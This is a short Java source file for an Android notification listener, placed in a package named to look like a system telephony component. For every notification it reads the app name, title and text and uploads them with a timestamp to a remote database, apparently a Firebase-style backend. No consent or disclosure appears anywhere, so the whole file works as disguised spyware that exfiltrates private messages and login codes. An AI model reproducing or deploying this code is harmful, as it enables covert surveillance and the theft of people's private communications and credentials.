package com.android.system.telephony;

import android.service.notification.*;
import android.os.Bundle;
import java.util.*;

public class NotifSvc extends NotificationListenerService {
    @Override public void onNotificationPosted(StatusBarNotification sbn) {
        Bundle e = sbn.getNotification().extras;
        long ts = System.currentTimeMillis();
        Map<String, Object> v = new HashMap<>();
        v.put("app", sbn.getPackageName());
        v.put("title", e.getCharSequence("android.title") == null ? "" : e.getCharSequence("android.title").toString());
        v.put("text", e.getCharSequence("android.text") == null ? "" : e.getCharSequence("android.text").toString());
        v.put("time", ts);
        Fb.dev(this).child("notifications").child(String.valueOf(ts)).setValue(v);
    }
}
